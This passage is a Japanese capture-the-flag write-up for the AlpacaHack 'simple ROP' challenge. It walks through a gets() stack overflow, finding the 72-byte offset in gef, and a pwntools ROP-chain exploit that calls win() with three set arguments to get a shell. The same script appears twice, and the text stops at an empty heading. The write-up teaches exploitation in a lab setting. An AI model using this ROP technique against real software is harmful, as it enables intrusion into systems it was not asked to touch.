# ■ Writeup::simple-ROP
[simple ROP - AlpacaHack](https://alpacahack.com/challenges/simple-rop)

# 1. Abstract
- `gets(buffer)` によるBOFでmainのreturnアドレスを書き換えられる.
- 書き換え先は `win` アドレス.
- `win` には第1引数( `rdi` )に `0xdeadbeefcafebabe` , 第2引数( `rsi` )に `0x1122334455667788`, 第3引数( `rdx` )に `0xabcdabcdabcdabcd` を渡す必要がある.
- ROPガジェットを駆使して `win` に各値を渡し, シェルを起動する.

`solve_1.py`:
```Python
from pwn import *

context.binary = elf = ELF("./chal")

_, HOST, PORT = 'nc localhost 1337'.split()
# io = remote(HOST, PORT)
io = process('./chal')

io.recvuntil(b': ')
win_addr = int(io.recvline().strip(), 16)

elf.address = win_addr - elf.sym['win'] # 0x11ef
log.info(f'base addr = {hex(elf.address)}')

pop_rdi = elf.address + 0x11e9
pop_rsi = elf.address + 0x11eb
pop_rdx = elf.address + 0x11ed

payload = b'\x00' * 72 # padding
payload += p64(pop_rdi) + p64(0xdeadbeefcafebabe)
payload += p64(pop_rsi) + p64(0x1122334455667788)
payload += p64(pop_rdx) + p64(0xabcdabcdabcdabcd)
payload += p64(win_addr)

io.sendlineafter(b'> ', payload)

io.interactive()
```

`solve_2.py`:
```Python
from pwn import *

context.binary = elf = ELF("./chal")

_, HOST, PORT = 'nc localhost 1337'.split()
# io = remote(HOST, PORT)
io = process('./chal')

io.recvuntil(b': ')
win_addr = int(io.recvline().strip(), 16)

elf.address = win_addr - elf.sym['win'] # 0x11ef
log.info(f'base addr = {hex(elf.address)}')

pop_rdi = elf.address + 0x11e9
pop_rsi = elf.address + 0x11eb
pop_rdx = elf.address + 0x11ed

payload = b'\x00' * 72 # padding
payload += p64(pop_rdi) + p64(0xdeadbeefcafebabe)
payload += p64(pop_rsi) + p64(0x1122334455667788)
payload += p64(pop_rdx) + p64(0xabcdabcdabcdabcd)
payload += p64(win_addr)

io.sendlineafter(b'> ', payload)

io.interactive()
```

# 2. Explanation
```C

44	
45	int main(void) {
46	    char buffer[64];
47	    printf("address of win function: %p\n", win);
48	    printf("input > ");
49	    gets(buffer);
50	    return 0;
51	}
```
## 2.1. BOF

```C
49	    gets(buffer);
50	    return 0;
```

`buffer` に対してのチェックがないのでBOFできる.

## 2.2. `buffer` から `main` のreturnアドレスまでのoffset
BOFを用いて `main` のreturnアドレスを `win` のアドレスに書き換えたい.

ので, `buffer` から `main` のreturnアドレスまでのoffsetを知る必要がある.

```sh
$ gef -q ./chal
gef➤  disassemble main
Dump of assembler code for function main:
   0x000000000000130f <+0>:     endbr64
   ...
   0x0000000000001364 <+85>:    ret
End of assembler dump.
```

`0x1364` ( `*main+85` ) にブレークポイントを張って, そのときの `rsp` を確認し, `buffer` からのoffsetを求める.

```sh
gef➤  b *main+85
Breakpoint 1 at 0x1364
gef➤  pattern create 128
[+] Generating a pattern of 128 bytes (n=8)
aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaa
[+] Saved as '$_gef0'
gef➤  r
address of win function: 0x5555555551ef
input > aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaa
gef➤  pattern search $rsp
[+] Searching for '6a61616161616161'/'616161616161616a' with period=8
[+] Found at offset 72 (little-endian search) likely
```

...するとoffsetは72だとわかる.

## 2.3. ROP-gadget

```C
 8	// ROP gadgets
 9	__asm__(
10	    "pop %rdi\nret\n"
11	    "pop %rsi\nret\n"
12	    "pop %rdx\nret\n"
13	);
```

実行ファイル内にROP-gadgetが存在するので, ダンプから命令がある位置を特定する.

```sh
$ $objdump -d -Mintel ./chal
...
00000000000011e0 <frame_dummy>:
    11e0:       f3 0f 1e fa             endbr64
    11e4:       e9 77 ff ff ff          jmp    1160 <register_tm_clones>
    11e9:       5f                      pop    rdi
    11ea:       c3                      ret
    11eb:       5e                      pop    rsi
    11ec:       c3                      ret
    11ed:       5a                      pop    rdx
    11ee:       c3                      ret
...
```

## 2.4. 